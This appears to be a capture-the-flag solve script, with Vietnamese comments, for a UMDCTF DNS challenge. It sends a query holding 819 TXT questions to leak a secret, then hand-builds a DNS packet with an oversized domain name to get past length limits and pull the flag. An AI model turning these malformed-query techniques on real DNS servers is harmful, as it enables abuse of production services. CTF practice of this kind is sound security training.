import struct
from pwn import *
from dnslib import DNSRecord, QTYPE, DNSQuestion

# Thiết lập log_level
context.log_level = 'info'

def build_manual_dns_packet(domain_str):
    """Tự xây dựng gói tin DNS Query TXT để bypass giới hạn độ dài của thư viện."""
    # 1. DNS Header (12 bytes)
    # ID=0x1234, Flags=0x0100 (Standard Query), Qs=1, Ans=0, Auth=0, Add=0
    header = struct.pack(">HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)
    
    # 2. Question Section: QNAME
    qname = b""
    for part in domain_str.split('.'):
        p_bytes = part.encode()
        # Mỗi label bắt đầu bằng 1 byte độ dài, sau đó là nội dung
        qname += struct.pack("B", len(p_bytes)) + p_bytes
    qname += b"\x00" # Kết thúc QNAME bằng null byte
    
    # 3. QTYPE (TXT = 16) và QCLASS (IN = 1)
    footer = struct.pack(">HH", 16, 1)
    
    return header + qname + footer

def solve():
    io = remote('challs.umdctf.io', 32323)
    
    def send_dns_query(payload):
        io.send(len(payload).to_bytes(2, 'big'))
        io.send(payload)
        try:
            res_len_data = io.recvn(2, timeout=5)
            res_len = int.from_bytes(res_len_data, 'big')
            return io.recvn(res_len, timeout=10)
        except: return None

    # --- BƯỚC 1: Lấy secret (Giữ nguyên như bạn đã làm thành công) ---
    print("[+] Đang lấy secret...")
    q = DNSRecord()
    for i in range(819):
        q.add_question(DNSQuestion(f"{i}.inside.info", QTYPE.TXT))
    
    resp = send_dns_query(q.pack())
    if not resp: return
    
    res_record = DNSRecord.parse(resp)
    secret_map = {}
    for rr in res_record.rr:
        try:
            idx = int(str(rr.rname).split('.')[0])
            secret_map[idx] = str(rr.rdata).strip('"')
        except: continue
    
    secret = "".join([secret_map.get(i, "") for i in range(819)])
    print("[+] Thu thập secret thành công!")

    # --- BƯỚC 2: Tái tạo target_domain ---
    k = 819
    sub_parts = [secret[i:i+63] for i in range(0, k - 63 + 1, 63)]
    target_domain = ".".join(sub_parts) + ".inside.info"
    
    # --- BƯỚC 3: Gửi gói tin thủ công để lấy Flag ---
    print(f"[+] Đang gửi gói tin manual cho domain dài {len(target_domain)} chars...")
    manual_payload = build_manual_dns_packet(target_domain)
    
    # Gửi lần thứ 2 (Server cho tối đa 2 lần)
    io.send(len(manual_payload).to_bytes(2, 'big'))
    io.send(manual_payload)

    try:
        res_len_data = io.recvn(2, timeout=5)
        res_len = int.from_bytes(res_len_data, 'big')
        final_resp = io.recvn(res_len, timeout=5)
        
        # Vì response cũng chứa cái tên miền siêu dài này, DNSRecord.parse có thể lại crash
        # Chúng ta sẽ thử parse, nếu lỗi thì tìm Flag bằng Regex trong đống bytes thô
        try:
            decoded_resp = DNSRecord.parse(final_resp)
            for rr in decoded_resp.rr:
                print(f"\n[★] FLAG: {rr.rdata}")
        except:
            print("[!] Không thể parse DNS response, đang tìm Flag trong raw bytes...")
            import re
            flag = re.findall(b"UMDCTF\{.*?\}", final_resp)
            if flag:
                print(f"\nFLAG: {flag[0].decode()}")
            else:
                print("[-] Không tìm thấy Flag trong dữ liệu trả về.")
                print(f"Raw data: {final_resp}")
    except Exception as e:
        print(f"[-] Lỗi nhận flag: {e}")

    io.close()

if __name__ == "__main__":
    solve()